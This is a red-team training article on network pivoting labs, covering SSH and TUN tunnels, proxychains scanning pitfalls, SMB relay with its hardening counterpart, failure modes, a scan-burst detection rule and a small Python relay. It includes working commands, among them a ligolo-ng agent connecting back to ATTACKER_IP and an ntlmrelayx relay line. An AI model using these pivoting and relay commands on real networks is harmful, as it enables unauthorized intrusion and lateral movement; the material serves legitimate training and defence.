# Pivoting labs: the shell is not the objective -- the routing table is

Pivoting is the skill that separates people who can pop a host from people who can take a network, and it is almost never taught with the rigor it deserves. Most lab exercises end at the first shell, which is exactly where the interesting part starts. I have spent years on internal engagements where the first foothold was trivial and everything after it was decided by how well the operator could move traffic -- quietly, reliably, and with an exit plan. These labs exist because pivoting is not a tool skill; it is a routing, OPSEC, and failure-mode skill, and you only learn the failure modes when your tunnel dies mid-operation. The lab design principle throughout: every exercise must include the questions a real engagement forces -- which protocols survive this tunnel, what artifacts does it leave on the pivot host, and what happens when it dies at hour three of a four-hour window.

## The transport budget: what every hop charges you

Before the mechanics, the model that decides technique selection in every engagement I lead: call it the transport budget. Every pivot transport charges three prices, and they never move together. The first price is protocol coverage -- what survives the tunnel (SOCKS carries TCP; TUN carries nearly everything; a plain forward carries one service). The second price is artifacts -- what a responder, an EDR, or an incident responder can find on the pivot host (a process from a temp path, a listening loopback port, a registry key that survives reboot). The third price is behavior on the wire -- how the tunneled traffic looks to flow telemetry compared to what that host normally does. The professional error is optimizing one price while ignoring the others: TUN agents buy protocol coverage with a process and a virtual interface; SSH dynamic forwards buy low artifact cost with TCP-only coverage and DNS-leak risk; `netsh portproxy` buys process-invisibility with a persistent registry artifact. Every pivot decision is a purchase against this budget, and the budget shrinks with every hop -- a two-hop TUN chain doubles the artifact surface and multiplies the wire-behavior anomaly, which is why hop count is an OPSEC decision. The labs below make the prices visible, because you cannot budget against costs you have never personally paid.

## You are injecting routes, not running commands

Every pivoting technique -- SSH dynamic forwards (`ssh -D 1080`), local forwards (`ssh -L`), `netsh interface portproxy` on Windows, Chisel over a reverse SOCKS, Ligolo-ng or similar TUN-based agents, socat relays -- reduces to one operation: injecting routes into your attack platform's routing table through a compromised host. The tool choice matters less than the questions each route forces you to answer. Which protocols survive this tunnel? SOCKS-based tunnels carry TCP only, so ping sweeps lie to you and UDP tools silently fail; TUN-based agents carry more of the stack and behave like a real interface. What artifacts land on the pivot host? A running process, a listening port, an established session -- each is incident-response surface, and each should be a deliberate choice, not a default. What happens when the tunnel dies? Every operator should lose a pivot mid-engagement in a lab at least once, because the recovery discipline -- knowing which routes are stale, re-establishing without duplicating listeners -- is only learned by breaking it. The two canonical builds I make every junior operator run until they are boring:

```
# SOCKS over SSH, the baseline every operator must understand first
ssh -D 1080 -f -N operator@10.10.10.5
proxychains nmap -sT -Pn -n --top-ports 100 10.20.0.0/24
```

```
# TUN-based routing with ligolo-ng: pivot side and attacker side
./proxy -selfcert -laddr 0.0.0.0:11601          # attacker
./agent -connect ATTACKER_IP:11601 -ignore-cert  # pivot host
# then: interface add ligolo; ip route add 10.20.0.0/24 dev ligolo
```

The difference between those two blocks is the curriculum: the SOCKS version teaches what breaks (ICMP, UDP, raw sockets), and the TUN version teaches what a real route feels like -- and why, once you have tasted it, you stop treating proxychains as a strategy.

## Proxychains is a crutch; know what it changes about your traffic

The default lab answer to "now what" is `proxychains nmap ...`, and it teaches the wrong lesson. Proxychains wraps TCP through the SOCKS listener: DNS resolution depends on `proxy_dns` configuration (silent DNS leaks are a classic OPSEC mistake), ICMP never traverses it (ping-based discovery lies), and timing degrades in ways that look like filtering when it is just latency. Half the "no hosts found on the second subnet" results in junior engagements are proxy artifacts. The arithmetic explains why the artifacts look like facts: a top-100-port TCP-connect scan of a /24 through a SOCKS tunnel is 25,400 connection attempts, each paying two extra round trips plus the SOCKS handshake -- at 40 ms RTT, a scan that touches every port on every host serializes into hours where a direct interface finishes in minutes, and the impatient operator reads the timeout floor as "filtered," which then walks into the report as a finding. The senior discipline is matching discovery technique to transport: TCP-connect scans through SOCKS with reduced thread counts (a SOCKS tunnel serializes far worse than a direct interface), `--proxies` in nmap with realistic expectations, TUN-style routing whenever full protocol coverage matters. The point that goes into reports: your scanning methodology must be designed for the transport, or you will write false findings with total confidence -- and the client will remediate a fiction.

## Relay and forwarding are different weapons, and the confusion has consequences

Port forwarding and relaying get lumped together in course material, and the conflation matters. Forwarding moves traffic you originate. Relaying moves someone else's authentication -- SMB relay being the canonical case, where a captured NTLM authentication from a victim is replayed at a third host that does not require SMB signing. The lab value of relay exercises is that they teach the trust model: the target does not see you, it sees the victim's authentication, and the attack succeeds or fails on signing requirements and the victim's local privileges, not on your tunnel quality. In the lab I always pair the relay exercise with the hardening exercise, because the defender lesson is specific and testable -- require SMB signing via GPO (`RequireSecuritySignature`), enable LDAP signing and channel binding, disable NTLM where the estate allows, and watch the same relay chain die at the first hop:

```
# relay lab: coerce and relay in one pane, defend in the other
ntlmrelayx.py -tf targets.txt -smb2support --remove-mic
# defender counterpart on the target estate:
#   GPO: Network security: LAN Manager auth level = Send NTLMv2 only
#   GPO: Microsoft network client: Digitally sign communications (always) = Enabled
```

Lateral primitives carry the same lesson in a different key: SSH-agent forwarding abuse (an agent socket left on a jump host lets the next hop sign challenges with keys it never exposes), and port-bending classes on Windows all show that forwarding primitives move trust as well as traffic, and every forward you leave running is a standing offer to whoever compromises the pivot host after you.

## Dual-homed hosts are the topology lesson every lab should force

The single most instructive pivoting lab is simple: a compromised host with two interfaces, each facing a network the other cannot reach directly. It forces every real decision -- which network to enumerate first, how to discover the second network (the pivot's routing table and ARP cache are the map: `route print` and `arp -a` on Windows, `ip route` and `ip neigh` on Linux; interfaces with no route entries still tell you something), and how to chain tunnels when one hop is not enough. Multi-hop chains -- pivot A to pivot B to the third network -- are where operators learn the discipline that decides real engagements: naming your tunnels, tracking which local ports map to which downstream services, keeping a written routing diagram. In a two-week engagement with six pivots, the operator who kept no diagram is reconstructing it from process listings at 2 a.m. while the client watches.

| Pivot transport | Protocols carried | Artifacts on pivot host | Failure mode you must rehearse |
|---|---|---|---|
| SSH -D (SOCKS) | TCP only | sshd session, listening loopback port | DNS leak via proxy_dns; ICMP lies |
| SSH -L local forward | single TCP service | sshd session, bound local port | silent breakage if target moves |
| netsh portproxy | single TCP service | registry key under Services\PortProxy | survives reboot -- cleanup discipline |
| Chisel reverse SOCKS | TCP | process from temp path, outbound beacon | process flagged by EDR |
| Ligolo-ng / TUN agent | near-full stack | process + virtual iface | stale kernel routes after drop |

## The operator decision path: forks in the tunnel

Fork one, the moment you get the second subnet's first host: enumerate through the SOCKS you have, or build the TUN route first? The tempting option is to keep working through SOCKS -- the tunnel exists, momentum is real. Wrong turn when the subnet speaks anything non-TCP: you will spend an hour producing confident findings about a network your transport cannot see -- the seven-host delta from our own lab cycle (proxychains saw four hosts, the TUN route saw eleven) is what that mistake costs in the best case. Spend the five minutes building the route when the objective subnet matters, then enumerate once, correctly. Fork two, the persistence trap: `netsh interface portproxy` is tempting for anything long-running because it survives reboot and leaves no process. My rule: forwards live and die with my sessions; only infrastructure documented and agreed may survive a reboot. Fork three, the recovery moment: the tunnel dies mid-operation and the tempting option is rerunning the same setup commands immediately. Wrong turn -- the old listener may still be bound on the pivot, the old routes still in your table, and the rerun produces a duplicate chain twice as detectable and twice as confusing. The right sequence is teardown first (kill stale routes locally, verify the pivot's listening state), rebuild, then re-verify one known-good target. Tunnel death is a lab exercise precisely because the recovery is procedural.

## OPSEC determines whether you keep the access

Every pivot is a detection opportunity: an unexpected outbound connection from a workstation to an internal server, a new listening port, a process from a temp path, a scan burst through one host. Lab pivoting ignores this because labs have no blue team -- so run pivoting exercises against a monitored range and read the detections back. What the blue team actually sees: Zeek/Suricata conn.log entries for the beacon from workstation to internal server; Windows Security Event 5156 stacks for the listening-and-forwarding pattern; netflow showing one host suddenly speaking to three subnets it never spoke to; and EDR telemetry on the process from the temp path. The cost accounting across transports: SSH dynamic forwards are the quietest -- they live inside an already-legitimate sshd session and produce almost no new host artifacts, at the price of TCP-only coverage. The loudest thing in the discipline is not the tunnel: it is scan volume, because thousands of connections from one interior host is a shape that survives every tunnel choice. Technique selection is made with that surface in mind: a TUN agent with DNS-and-TLS-shaped traffic is a different risk profile than a raw reverse shell chained through three hosts with repeated scan bursts, and the choice is written before the engagement. The pivot that gets detected is the pivot you lose, and losing a pivot mid-chain can mean losing the operation.

## Failure modes: when the chain breaks and how it lies

Every transport fails in a signature way, and the failure usually looks like a network fact. The SSH forward dies silently: your local listener stays bound, connections hang or reset, indistinguishable from "target went down" -- the operator's test is one known-good target through the tunnel every time the chain is touched, and the wrong recovery is rerouting around a dead hop and treating the new path's results as comparable. The TUN agent loses its process (crash, OOM, an EDR finally noticing) while the kernel routes remain: your attack box has routes to nothing and every tool reports timeouts that read as filtering; the wrong recovery is adding routes, the right one is verifying the agent process and handshake before touching the routing table. Proxychains leaks DNS: the target resolves through your resolver instead of the pivot's, misreporting internal names and handing your presence to a DNS log nobody watched -- the fix is `proxy_dns` discipline or `socks5h`-style resolution, and the way you notice is comparing a resolved name's source against expectations. The portproxy forward keeps working after you forget it -- the failure that only shows up in the debrief, or in someone else's incident, which is why the teardown checklist exists before the setup commands. And the failure that ends engagements: one dead middle host makes three downstream networks vanish simultaneously, and the operator who kept no diagram cannot say which hop failed. Rehearse each until the recovery is boring: in an engagement the tunnel dies at hour three of a four-hour window, and boring is the difference between a paused operation and a lost one.

In one lab cycle we ran identical second-subnet discovery through proxychains and through a TUN agent against the same target range -- proxychains reported four hosts, the TUN route reported eleven, and the seven missing hosts were all devices that only answered ARP or UDP, invisible to a TCP-only tunnel. That seven-host delta is the entire argument here in one number: the tunnel is part of your methodology, and a finding produced through the wrong transport is a finding about your tooling, not the network. The shell is not the objective -- the routing table is, and the operator who can rebuild a lost chain in ten minutes without leaving a duplicate listener has learned the actual skill.

Every pivot drill should end with one question: could you rebuild this chain from scratch, blind, in under ten minutes? Track the numbers -- 3 hops + 1 SOCKS listener = 4 moving parts, and a relay that adds about 40ms per hop turns a 12ms direct probe into a 132ms round trip, which is exactly the latency budget your tooling has to tolerate.

## The dialectic: the strongest anti-pivot defense is egress segmentation -- and it leaks at the management plane

Segmentation done well means a compromised workstation cannot reach the third subnet, and the lab's whole lesson is how much that costs the attacker. The leak is the management plane: out-of-band NICs, hypervisor hosts, IPMI, the jump host everyone shares. Those paths exist outside the segment policy because they predate it, and every real environment this method has tested had at least one route from a user VLAN to a management interface that no diagram showed. The attacker's eye goes there first, because the defender's model says the route does not exist -- and an unmodeled route is worth more than a modeled weakness. So the dialectic loops: segmentation is only as strong as the asset inventory of its exceptions, and exceptions are exactly the things inventories miss. The defender's honest position is to treat management-plane egress as a first-class rule set, scoped tighter than user egress, audited more often -- and to accept that a hypervisor compromise is game over, which makes hypervisor hardening the real control, not the VLAN map.

## End-to-end trace: one packet from attack box to third subnet

Follow the packet and the operator's decisions together. (1) Foothold -- access on a dual-homed host in subnet A; the route table shows an interface into subnet B and nothing toward the target. (2) Choice point -- proxychains over a dynamic forward would work but serializes everything through one TCP stream. (3) Transport -- SSH dynamic forwarding for interactive work, a plain TCP forward for the one tool that breaks through SOCKS; both choices recorded in the opsec ledger with the ports they will make visible. (4) Second hop -- subnet B holds another dual-homed host; a second listener chains onto the first, and latency is the new budget line -- every tool's timeout gets re-derived from the measured round trip. (5) Reach -- subnet C arrives; scan rates drop to a floor because the interior SOC sees east-west volume, not perimeter volume. (6) Exit plan -- every listener's kill command is written before the next tool runs, so teardown is one paste, not archaeology. The trace's lesson: the packet never made a decision; three forks did, and each alternative was a different detection signature.

## Actor tiers on the same weakness

A commodity intrusion runs a public tunneling binary at defaults, which beacon-detects within hours because the handshake pattern is fingerprinted; their pivot dies with the foothold. A patient operator layers native tools -- SSH, port forwards built from living OS binaries -- and their traffic hides inside admin noise, at the price of moving slowly and keeping a meticulous ledger. A state-tier adversary treats the pivot as a logistics problem: pre-staged relays on rented infrastructure, custom protocol mimicry, and they assume the management plane is reachable because it is, everywhere. Detection tiers accordingly: the first falls to beacon analytics, the second to east-west baseline shifts, and the third to nothing except the inventory discipline that removes the unmodeled route they were counting on.

## Detection artifact: the interior scan burst

```text
# detection_rule: interior scan burst on east-west flows
# intent: surface recon behavior that pivots produce and insiders cause
DATA:      netflow / firewall logs, interior zones only
WINDOW:    60s sliding
PATTERN:   single source contacting >= 25 distinct interior destinations
           on >= 3 distinct destination ports (SYN-only weighting)
ENRICH:    source host asset class (server vs workstation vs management)
ALERT:     workstation source -> P2, page; servers talk mesh by design
ALERT:     management-plane source -> P1 regardless of volume
SUPPRESS:  documented scanners by ticket ID; SCCM/WSUS maintenance windows
HUNT:      same pattern at 10 destinations over 10 min = slow scan, separate rule
```

Tune it against a known-good interior scan before trusting it; the false-positive cost of this rule is why many teams disable it, and the fix is suppression discipline, not deletion.

## What I would hunt next

Two open questions. First: latency as a pivot fingerprint -- tunneling multiplies round-trip time in characteristic ways, and an interior service that suddenly responds at 4x its historical latency may be telling you about a relay two hops away; nobody baselines latency per interior pair, and I suspect the data is already sitting in the APM tooling. Second: route-table telemetry -- EDR agents see local routing tables and almost nobody alerts on new persistent routes, which is the single most direct artifact a pivot leaves on the compromised host. Both are cheap to test in a lab built exactly like the ones this file trains on.

## Proof of concept

v5-poc/pivoting-labs-poc.py is the pivot reduced to stdlib: a `relay` mode that forwards one hop (chain it for a double pivot), and a `probe` mode that measures direct reachability first, then RTT through each relay. The pump core:

```python
def c2u():
    try:
        while True:
            data = client.recv(65536)
            if not data:
                break
            upstream.sendall(data)
    except OSError:
        pass
    upstream.shutdown(socket.SHUT_WR)

t = threading.Thread(target=c2u, daemon=True)
t.start()
while True:
    data = upstream.recv(65536)
    if not data:
        break
    client.sendall(data)
```

Expected output: `[direct]` line showing the internal target is unroutable from the attacker, then `[chain ]` lines per relay with connect RTT -- the multiplier per hop is the pivot fingerprint latency telemetry can see.

## The lab

v5-lab/pivoting-labs-lab.yml builds the topology in three containers: attacker and pivot share the dmz network, the target sits on an `internal: true` network with no route from the attacker. Start the relay on the pivot, probe from the attacker, watch the direct check fail and the chained check answer.

---

**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.
